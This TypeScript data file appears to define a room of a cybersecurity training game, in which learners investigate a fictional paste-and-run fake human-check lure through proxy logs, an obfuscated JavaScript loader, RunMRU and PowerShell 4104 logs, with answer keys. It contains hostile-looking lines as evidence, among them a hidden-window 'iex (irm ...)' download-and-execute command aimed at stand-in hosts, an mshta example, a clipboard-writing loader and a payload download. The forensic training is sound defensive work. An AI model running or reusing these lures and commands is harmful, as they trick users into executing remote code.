import type { RoomExperience } from "./types";

// "Operation Paste Trap" for the "paste-trap" room: a fake human-check lure on MedCore's front-desk
// PC, worked on the analysis workstation (src/lib/machine) over image "paste-trap"
// (src/lib/missions/machines/pasteTrap.ts) with js-beautify, decode, rip, chainsaw and grep.
// Station task ids must match the room's task order exactly (see getRoomExperience).
//
// TASK ORDER: r1 (case letter), r2 (paste lures, the proxy, peeling a loader) | q1, mt1, m1 (the
// page and the script) | m2 (peel the loader) | r3 (RunMRU, TypedPaths, 4104), q2, m3 (what she ran,
// and when) | m4 (the chain, the script blocks, the call-out) | m5 (the block list, the finding with its ATT&CK line), o1 (boss).
//
// Signature: the decode bench. Every lab is field work on ANOTHER site's evidence (Tandartspraktijk
// Kade, PC KADE-BALIE1, fictional): a four-source trace from the proxy to the hive, a beautified
// loader to read, a rotation worksheet, rip output to read, and a 4104 worksheet. Missions are the
// graded practice. Scene: its own island campus (facilitypastetrap). No films.

const OTHER = "KADE-BALIE1";

export const PASTE_TRAP: RoomExperience = {
  roomId: "paste-trap",
  codename: "Operation Paste Trap",
  theme: "lures",
  handler: { name: "Joost Hendriks", role: "SOC Lead, MedCore Regional Hospital Network" },
  briefing: [
    "MedCore. A regional hospital network, and an outpatient clinic whose front desk orders gloves from the same supplier every month.",
    "Monday morning the supplier's page asked the receptionist to prove she was human: press Windows + R, Ctrl + V, Enter.",
    "A window flashed. The SOC isolated the PC twenty minutes later. The lure, the proxy log and the PC's hive and event logs are on your bench.",
    "Decode the lure without running it, prove what she ran and when, and follow PowerShell layer by layer to what it left behind.",
  ],
  mission: "On your analysis workstation: find the injected script, peel its string array, escapes, Base64 and charCode layers to the exact clipboard command, prove the paste and its minute from RunMRU, confirm the fetch in the proxy, read every script block PowerShell logged, name the call-out, build a block list that spares the supplier, and write the finding with its ATT&CK line.",
  estimate: "~110 min",
  look: { primary: "#5eead4", secondary: "#fbbf24", warn: "#fb7185" },
  scene: "facilitypastetrap",
  layout: "facility",
  stations: [
    {
      id: "letter",
      label: "The Case Letter",
      topic: "The front desk and what is known · paste-and-run lures · finding an injected script · Squid combined logs · peeling a loader by hand",
      tagline: "Read the letter, learn the bench",
      building: "reception",
      taskIds: ["paste-trap-r1", "paste-trap-r2"],
    },
    {
      id: "page",
      label: "The Page and the Script",
      topic: "Rotation arithmetic · one layer, one step · the compromised site · the injected loader · who else met it",
      tagline: "Which line does not belong?",
      building: "lab",
      taskIds: ["paste-trap-q1", "paste-trap-mt1", "paste-trap-m1"],
    },
    {
      id: "peel",
      label: "Peel the Loader",
      topic: "js-beautify · the string array and its rotation · the branch · Base64 and charCode arithmetic",
      tagline: "What did the clipboard get?",
      building: "archive",
      taskIds: ["paste-trap-m2"],
    },
    {
      id: "runbox",
      label: "The Run Box Remembers",
      topic: "NTUSER.DAT · RunMRU and MRUList · TypedPaths · RegRipper · Sysmon for Run-box launches · script block logging",
      tagline: "What was pasted, and when?",
      building: "vault",
      taskIds: ["paste-trap-r3", "paste-trap-q2", "paste-trap-m3"],
    },
    {
      id: "blocks",
      label: "Every Layer, Logged",
      topic: "The process chain · 4104 blocks and levels · the XOR key · the call-out",
      tagline: "What did PowerShell really run?",
      building: "control",
      taskIds: ["paste-trap-m4"],
    },
    {
      id: "finding",
      label: "The Finding",
      topic: "The block list · the written finding · the morning, in order",
      tagline: "Could it happen again?",
      building: "ticket",
      taskIds: ["paste-trap-m5", "paste-trap-o1"],
      boss: true,
    },
  ],
  briefings: {
    "paste-trap-r1": [
      {
        kind: "trace",
        title: "From the Overlay to the Process",
        hints: ["In the proxy rows, compare each request's host with the practice's own domain. A script from somewhere else, loaded right after the page, is the injection.", "Then follow the chain in order: the request the pasted command made, the process whose parent is explorer.exe, and the registry value that stores what was typed into the Run box."],
        teaches: "Following a fake human check across four sources: the proxy log, the page, the Run box and the process that started. It practices the case letter and the reading's paste-lure chain. On the job this trace tells you whether a 'verify' click became code running on the host.",
        primer: {
          title: "Four sources, one chain",
          points: [
            "**Proxy log:** the page request, then a script from a host that is not the site's own.",
            "**Page source:** the injected script tag that loads it.",
            "**RunMRU:** what the user pasted into Win+R, in NTUSER.DAT.",
            "**Process events:** powershell.exe or mshta.exe with explorer.exe as the parent, seconds after the paste.",
          ],
          example: {
            label: "The same chain at a bakery",
            lines: [
              "09:14:02 GET https://bakery.example/order/, then 09:14:03 GET https://cdn.verify-box.example/v.js.",
              "09:14:40 RunMRU gains mshta https://verify-box.example/c; 09:14:41 mshta.exe starts, parent explorer.exe.",
            ],
          },
        },
        prompt: `A dental practice's front-desk PC, ${OTHER}, met a fake human check. Follow it through four sources, the way the case will ask you to. This lab works in UTC: the proxy's local times (+0200) are already converted.`,
        lead: "Service desk call at 12:10 UTC: the receptionist of Tandartspraktijk Kade says a 'verify' box made her press Win+R.",
        steps: [
          {
            id: "script", source: "proxy access.log · client 10.40.2.17 · 12:02 UTC",
            ask: "Which request is the script that does not belong to the practice's own site?",
            columns: ["time (UTC)", "request", "user agent"],
            rows: [
              ["12:02:11", "GET https://kade-tandarts.example/bestellen/", "... Edg/142.0.0.0"],
              ["12:02:11", "GET https://kade-tandarts.example/wp-includes/js/jquery/jquery.min.js?ver=3.7.1", "... Edg/142.0.0.0"],
              ["12:02:12", "GET https://cdn.formcheck.example/r/fc.js", "... Edg/142.0.0.0"],
              ["12:02:12", "GET https://www.googletagmanager.com/gtag/js?id=G-K4D3T2N8P1", "... Edg/142.0.0.0"],
            ],
            answer: 2,
            why: "A host the site uses for nothing else, no version tag, requested with only the site's origin as Referer. jQuery is the site's own and gtag.js comes with the practice's measurement ID.",
            learned: "12:02:12 fc.js from cdn.formcheck.example",
          },
          {
            id: "fetch", source: "proxy access.log · client 10.40.2.17 · 12:02 to 12:04 UTC",
            ask: "Which request did the pasted command make?",
            columns: ["time (UTC)", "request", "user agent"],
            rows: [
              ["12:02:58", "GET https://cdn.formcheck.example/r/p?s=2", "... Edg/142.0.0.0"],
              ["12:03:14", "GET https://cfg.formcheck.example/s", "Mozilla/5.0 (Windows NT; Windows NT 10.0; nl-NL) WindowsPowerShell/5.1.19041.6216"],
              ["12:03:40", "CONNECT outlook.office365.com:443", "-"],
            ],
            answer: 1,
            why: "No Referer and a WindowsPowerShell user agent: Invoke-RestMethod, not the browser. The p?s=2 request is the script reporting the click, from Edge.",
            learned: "12:03:14 PowerShell fetches cfg.formcheck.example/s",
          },
          {
            id: "proc", source: "Sysmon 1 · KADE-BALIE1 · 12:01 to 12:04 UTC",
            ask: "Which process did the paste start?",
            columns: ["UtcTime", "Image", "ParentImage", "CommandLine (start)"],
            rows: [
              ["12:01:05", "msedge.exe", "msedge.exe", "--type=renderer --lang=nl"],
              ["12:03:12", "powershell.exe", "explorer.exe", "\"C:\\WINDOWS\\system32\\WindowsPowerShell\\v1.0\\PowerShell.exe\" -w h -c \"iex (irm ...)\""],
              ["12:03:12", "conhost.exe", "powershell.exe", "\\??\\C:\\WINDOWS\\system32\\conhost.exe 0xffffffff -ForceV1"],
            ],
            answer: 1,
            why: "explorer.exe owns the Run box, so its child is what Win+R started. conhost.exe is only the console of that PowerShell.",
            learned: "12:03:12 explorer.exe > PowerShell -w h",
          },
          {
            id: "hive", source: "rip -p runmru · NTUSER.DAT of KADE\\j.mol",
            ask: "Which line holds the pasted text exactly as it was entered?",
            columns: ["line"],
            rows: [
              ["LastWrite Time 2026-10-16 12:03:12Z"],
              ["MRUList = bca"],
              ["a   mspaint\\1"],
              ["b   powershell -w h -c \"iex (irm 'https://cfg.formcheck.example/s')\" # OK\\1"],
              ["c   \\\\KADE-NAS\\scans\\1"],
            ],
            answer: 3,
            why: "Value b, first in MRUList, so it is the entry the 12:03:12 LastWrite dates. The \\1 is Explorer's marker; the rest is exactly what was pasted, comment included.",
            learned: "RunMRU b: the pasted command, 12:03:12 UTC",
          },
        ],
        fieldNote: "On a real case these four sources sit in four places: the proxy or secure web gateway, the EDR or SIEM for Sysmon, and a triage collection for the hive. Bring them to one UTC timeline before you write a single conclusion.",
      },
    ],
    "paste-trap-r2": [
      {
        kind: "reader",
        title: "Read a Beautified Loader",
        hints: ["Look for the self-calling function that pushes shift() back onto the array: the number passed to it sets the rotation.", "The accessor function subtracts a fixed value before indexing; read it as written. The branch is the line with a condition that picks one of two calls."],
        teaches: "Reading an obfuscated loader after js-beautify to find its string array, rotation, index offset and branch. It practices the reading's layers and the rotated-string-array method. On the job you decode loaders statically, because running them hands the attacker a victim.",
        primer: {
          title: "The three parts of a string-array loader",
          points: [
            "**The array:** every readable string, hex-escaped, in one var at the top.",
            "**The rotation:** a loop that pushes shift() back onto the array N times, so index 0 is no longer the first string written.",
            "**The decoder:** a function that subtracts a fixed offset (often 0x10 or similar) before indexing.",
            "Then find the branch: the condition (often the user agent) that picks which payload runs.",
          ],
          example: {
            label: "Another loader's skeleton",
            lines: [
              "var _0xa = [...]; (function(a, n){ ... a.push(a.shift()) ... }(_0xa, 0x1c));",
              "var _0xd = function(i){ i = i - 0x20; return _0xa[i]; }: rotation 0x1c, offset 0x20.",
            ],
          },
        },
        prompt: `The script injected into the practice's page (cdn.formcheck.example/r/fc.js), after js-beautify and with the long array shortened. Read it the way you will read the case's loader: find the rotation, the offset and the branch.`,
        source: "js-beautify fc.js (array shortened) · seen on KADE-BALIE1",
        lines: [
          "var _0x5a = ['\\x69\\x6e\\x64\\x65\\x78\\x4f\\x66', ... 12 strings ...];",
          "(function(_0x1b, _0x7c) {",
          "    var _0x2e = function(_0x44) {",
          "        while (--_0x44) {",
          "            _0x1b['push'](_0x1b['shift']());",
          "        }",
          "    };",
          "    _0x2e(++_0x7c);",
          "}(_0x5a, 0x2f));",
          "var _0x3f = function(_0x61, _0x0d) {",
          "    _0x61 = _0x61 - 0x10;",
          "    return _0x5a[_0x61];",
          "};",
          "var _0x8b = navigator[_0x3f(0x10)][_0x3f(0x11)](_0x3f(0x15)) !== -0x1;",
          "var _0x4c = _0x8b ? _0x9c(_0x3f(0x1a), 0x4) : _0x9c(_0x3f(0x19), 0xc);",
          "navigator[_0x3f(0x13)][_0x3f(0x14)](_0x4c);",
        ],
        notes: {
          0: "The string array, written in a rotated order, every character hex-escaped.",
          1: "An immediately invoked function that receives the array and a count.",
          3: "Runs once per count: the loop that does the rotating.",
          4: "One left rotation: the first string moves to the end.",
          7: "Called with the count plus one, so the loop runs exactly count times.",
          9: "The accessor every string lookup goes through.",
          11: "Reads the rotated array.",
          13: "A test on the browser's user agent: the condition for the branch.",
          15: "Writes the chosen string to the clipboard (clipboard, writeText).",
        },
        objectives: [
          { id: "rot", type: "line", task: "Tap the line that sets how many times the array is rotated.", hint: "The count is the second argument of the call that runs the function.", answer: [8], why: "0x2f (47) is passed as _0x7c, and _0x2e(++_0x7c) loops while(--c): 47 left rotations. With 12 strings that is 47 mod 12 = 11 places." },
          { id: "off", type: "value", task: "Type the accessor's offset as written (hex).", hint: "The accessor subtracts it before reading the array.", answer: ["0x10"], why: "Every call's argument minus 0x10 is the index into the rotated array: _0x3f(0x15) reads rotated index 5." },
          { id: "branch", type: "line", task: "Tap the line that decides which command is built.", hint: "Look for the ternary.", answer: [14], why: "_0x8b (true when the user agent contains the string _0x3f(0x15) resolves to) picks blob 0x1a with offset 0x4, otherwise blob 0x19 with 0xc. Two commands, one victim: you will need her browser." },
        ],
        lesson: "A beautified loader reads in three moves: the rotation count in the IIFE's call, the offset in the accessor, and the condition that picks the payload. Everything else is lookups through the accessor.",
        fieldNote: "This is the same shape that public JavaScript obfuscators produce by default. On a real case, save the beautified file to your case folder and work on that copy; the original goes into evidence with its hash.",
      },
      {
        kind: "worksheet",
        title: "Resolve the Calls",
        hints: ["Apply the formula in order: subtract the offset from the call's argument, add the rotation remainder, take the result modulo 12, then add one for the listing line.", "For the last question, skip the rotation step: index straight into the list as written and see which string you would wrongly read."],
        teaches: "Undoing the rotation and offset by hand to read what each decoder call returns. It practices the reading's method for a rotated string array. On the job this turns unreadable calls into the real names, such as clipboard.writeText, that show what the loader does.",
        primer: {
          title: "Undo the rotation with modular arithmetic",
          points: [
            "With n strings rotated r times, rotated index i is written index (i + r) mod n.",
            "The decoder subtracts the offset first: i = x minus offset.",
            "A cat -n listing counts from 1, so listing line = written index + 1.",
            "Check one call you can guess, such as navigator's userAgent, before trusting the rest.",
          ],
          example: {
            label: "Eight strings, rotated 3 times, offset 0x08",
            lines: [
              "Call with x = 0x0a: i = 2; written index (2 + 3) mod 8 = 5; listing line 6.",
            ],
          },
        },
        prompt: `The same loader's array, listed with cat -n after js-beautify -x (12 strings, rotated 0x2f times, offset 0x10). Fill the arithmetic: written index = (x - 0x10 + 11) mod 12, listing line = written index + 1.`,
        caption: "js-beautify -x fc.js | sed -n 1p | grep -o \"'[^']*'\" | cat -n",
        columns: ["line", "string as written"],
        rows: [
          ["1", "indexOf"], ["2", "Windows"], ["3", "clipboard"], ["4", "writeText"], ["5", "Firefox/"], ["6", "split"],
          ["7", "fromCharCode"], ["8", "click"], ["9", "MTI0LDEyMyw..."], ["10", "MTEzLDExOSw..."], ["11", "getElementById"], ["12", "userAgent"],
        ],
        questions: [
          { id: "ua", q: "What does _0x3f(0x10) return?", hint: "0x10 - 0x10 = 0; (0 + 11) mod 12 = 11; line 12.", answer: ["userAgent"], why: "Rotated index 0 is written index 11, line 12: navigator[userAgent], which is exactly what the code needs there. A call whose context you can predict is how you check your arithmetic." },
          { id: "edge", q: "What does _0x3f(0x15) return (the string the branch tests for)?", hint: "0x15 - 0x10 = 5; (5 + 11) mod 12 = 4; line 5.", answer: ["Firefox/"], why: "Written index 4, line 5: 'Firefox/'. The test is true only for Firefox, so the victim's Edge browser (Edg/142.0.0.0 in the proxy log) takes the other branch." },
          { id: "blob", q: "On which listing line is the blob a non-Firefox browser such as her Edge decodes, _0x3f(0x19)?", hint: "0x19 - 0x10 = 9; (9 + 11) mod 12 = 8.", answer: ["9"], why: "Written index 8, line 9: MTI0LDEyMyw..., Base64 of 124,123,... and 124 - 12 is 'p', the start of powershell." },
          { id: "trap", q: "If you forgot the rotation, which string would you wrongly take for _0x3f(0x15)?", hint: "Index 5 straight from the written list, line 6.", answer: ["split"], why: "Line 6, 'split': plausible in a loader, and wrong. That is why you check against a call whose meaning the context gives away." },
        ],
        fieldNote: "Analysts keep a small awk or spreadsheet for this arithmetic. The same two numbers (rotation count mod length, and the offset) resolve every call in the file, so write them at the top of your notes.",
      },
    ],
    "paste-trap-r3": [
      {
        kind: "reader",
        title: "Read the Run Box",
        hints: ["Find the MRUList line: its letters give the order of use, most recent on the left.", "The key's LastWrite time belongs to the most recent change, so it dates only the command named by the leftmost letter."],
        teaches: "Reading RegRipper's runmru output to say what the user ran last and when. It practices the reading's RunMRU section: MRUList order and the key's LastWrite time. On the job this is the record that proves a pasted command was really typed into Win+R.",
        primer: {
          title: "How RunMRU is ordered",
          points: [
            "Each command is stored under a letter (a, b, c) and ends with \\1.",
            "**MRUList** gives the order, most recent first: 'cab' means c was run last.",
            "The key's **LastWrite** time dates only the most recent change, so it dates the first letter in MRUList.",
            "The other entries need other evidence for their times.",
          ],
          example: {
            label: "One user's Run box at a garage",
            lines: [
              "LastWrite 2026-04-02 10:15:30Z, MRUList = bca, a = notepad, b = cmd /c start https://x.example, c = calc.",
              "Last run: b, at about 10:15:30Z. a and c were earlier, with no time of their own.",
            ],
          },
        },
        prompt: `RegRipper's runmru plugin on the hive of KADE\\j.mol from ${OTHER}, collected after she logged off. Decide what she ran last, and when.`,
        source: "rip -r NTUSER.DAT -p runmru · KADE-BALIE1",
        lines: [
          "runmru v.20200525",
          "(NTUSER.DAT) Gets contents of user's RunMRU key",
          "RunMru",
          "Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU",
          "LastWrite Time 2026-10-16 12:03:12Z",
          "MRUList = bca",
          "a   mspaint\\1",
          "b   powershell -w h -c \"iex (irm 'https://cfg.formcheck.example/s')\" # OK\\1",
          "c   \\\\KADE-NAS\\scans\\1",
        ],
        notes: {
          0: "The plugin's name and version (its own banner).",
          1: "The hive type it expects and what it reads.",
          3: "The key path inside the hive.",
          6: "Value a: the first command ever added to this list. Letters record when an entry was first added, not when it was last used.",
          8: "Value c: a network share opened from the Run box. Ordinary front-desk work.",
        },
        objectives: [
          { id: "order", type: "line", task: "Tap the line that tells you the order the commands were used in.", hint: "Value names are printed alphabetically; one line is not a command.", answer: [5], why: "MRUList = bca: b most recent, then c, then a. The listing below it is alphabetical, so it says nothing about time." },
          { id: "last", type: "line", task: "Tap the command that was run most recently.", hint: "The first letter of MRUList.", answer: [7], why: "b, the pasted PowerShell. It is the only entry the LastWrite time dates." },
          { id: "when", type: "value", task: "Type the time the most recent command was run (hh:mm:ss, UTC).", hint: "The key's LastWrite.", answer: ["12:03:12"], why: "12:03:12 UTC, the moment Explorer reordered MRUList for b. Sysmon 1 for the PowerShell it started agrees to the second." },
        ],
        lesson: "Read RunMRU in this order: MRUList first, then the value its first letter names, then LastWrite for that value only. The \\1 at the end is Explorer's, and the letters are never a timeline.",
        fieldNote: "RunMRU comes from a triage collection (KAPE's RegistryHivesUser target) or a live reg query. If the user was still logged on at collection, replay the hive's transaction logs before trusting the newest entries.",
      },
      {
        kind: "worksheet",
        title: "Three Blocks, One Process",
        hints: ["Group the rows by ProcessID, and set aside the block that comes from a script file with a path at logon time.", "In the pasted process, compare the Level column: one block is marked as a warning rather than verbose. Read its text for the key the decoding loop uses."],
        teaches: "Grouping PowerShell 4104 script blocks by process and telling the pasted command from its stages and from routine scripts. It practices the reading's script block logging section. On the job 4104 shows what PowerShell really ran, after every layer of obfuscation was unwrapped.",
        primer: {
          title: "Reading 4104 events",
          points: [
            "**ProcessID** groups the blocks one PowerShell session ran.",
            "**Path** is filled for a script file and empty for typed or pasted commands.",
            "**Level 3 (Warning)** means PowerShell's own list flagged the block as suspicious; Level 5 (Verbose) is ordinary logging.",
            "A logon script with a path, at logon time, is routine.",
          ],
          example: {
            label: "Two blocks at an accountant's PC",
            lines: [
              "08:30:02, ProcessID 3104, Path C:\\Scripts\\map.ps1: the logon script.",
              "11:20:15, ProcessID 7720, Path empty, iex (irm ...): a pasted command.",
            ],
          },
        },
        prompt: `Every 4104 event on ${OTHER} that morning, from chainsaw search. Work out which belong to the paste and what each one is.`,
        caption: "chainsaw search -t 'Event.System.EventID: =4104' Logs/ (fields shortened)",
        columns: ["TimeCreated (UTC)", "Level", "ProcessID", "Path", "ScriptBlockText (start)"],
        rows: [
          ["2026-10-16 08:40:31", "5", "2216", "C:\\ProgramData\\Kade\\login.ps1", "New-PSDrive -Name S -PSProvider FileSystem -Root \\\\KADE-NAS\\scans"],
          ["2026-10-16 12:03:13", "5", "5120", "", "iex (irm 'https://cfg.formcheck.example/s') # OK"],
          ["2026-10-16 12:03:14", "3", "5120", "", "$k = 0x5a; $b = [Convert]::FromBase64String('...')"],
          ["2026-10-16 12:03:14", "5", "5120", "", "Invoke-WebRequest -Uri 'https://cfg.formcheck.example/p.bin' -OutFile $f"],
        ],
        questions: [
          { id: "pid", q: "Which ProcessID ran the pasted command?", hint: "The block that is the command itself.", answer: ["5120"], why: "5120 compiled the iex (irm ...) block and both blocks after it: one process, three layers. 2216 is the morning logon script, with a Path." },
          { id: "level", q: "Which Level marks the obfuscated loader?", hint: "It contains FromBase64String.", answer: ["3"], why: "Level 3 (Warning): PowerShell's own suspicious-string check fired on FromBase64String. It would have done so even without the logging policy." },
          { id: "key", q: "Which XOR key would you use to check the decoding yourself?", hint: "The loader block sets it.", answer: ["0x5a"], why: "$k = 0x5a. decode 'from-base64 | xor 0x5a' on the loader's Base64 must give the third block exactly." },
        ],
        fieldNote: "In a SIEM, script block logging is usually searched by the 4104 text itself; on a triage collection, chainsaw or EvtxECmd read the EVTX. Either way, group the blocks by process ID before you read them, so one session reads as one story.",
      },
    ],
  },
};
